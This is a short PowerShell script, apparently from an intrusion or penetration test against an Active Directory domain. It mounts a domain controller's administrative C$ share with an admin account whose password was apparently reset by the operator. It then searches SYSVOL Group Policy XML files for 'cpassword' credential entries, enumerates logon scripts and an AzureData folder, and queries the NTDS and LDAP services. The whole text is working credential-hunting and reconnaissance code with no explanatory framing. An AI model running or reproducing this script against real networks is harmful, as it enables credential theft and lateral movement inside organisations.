$ErrorActionPreference='Continue'
net use Z: \\10.10.1.10\C$ /user:corp.mizanchain.com\adm.r.cruz '<adm.r.cruz password set with net user>' 2>&1 | Out-Null
$base='Z:\Windows\SYSVOL\sysvol\corp.mizanchain.com'
"=== ROOT"; (Get-ChildItem $base -ErrorAction SilentlyContinue | Select Name,Mode,Length | Out-String)
"=== GPP_XML"
$xml = Get-ChildItem $base -Recurse -File -Include *.xml -ErrorAction SilentlyContinue
"xmlcount=" + $xml.Count
foreach($f in $xml){ $m=Select-String -Path $f.FullName -Pattern 'cpassword' -SimpleMatch -ErrorAction SilentlyContinue; if($m){ "FILE "+$f.FullName; ($m.Line -replace '\s+',' ' | Select -First 3) } }
"=== SCRIPTS"
Get-ChildItem "$base\scripts" -Recurse -File -ErrorAction SilentlyContinue | Select -First 100 FullName,Length | Format-Table -Auto | Out-String -Width 200
"=== AZUREDATA"
(Get-ChildItem 'Z:\AzureData' -Recurse -Depth 2 -ErrorAction SilentlyContinue | Select -First 80 FullName,Length | Out-String -Width 200)
"=== SCM"
(sc.exe \\10.10.1.10 query NTDS 2>&1 | Out-String)
(sc.exe \\10.10.1.10 query LDAP 2>&1 | Out-String)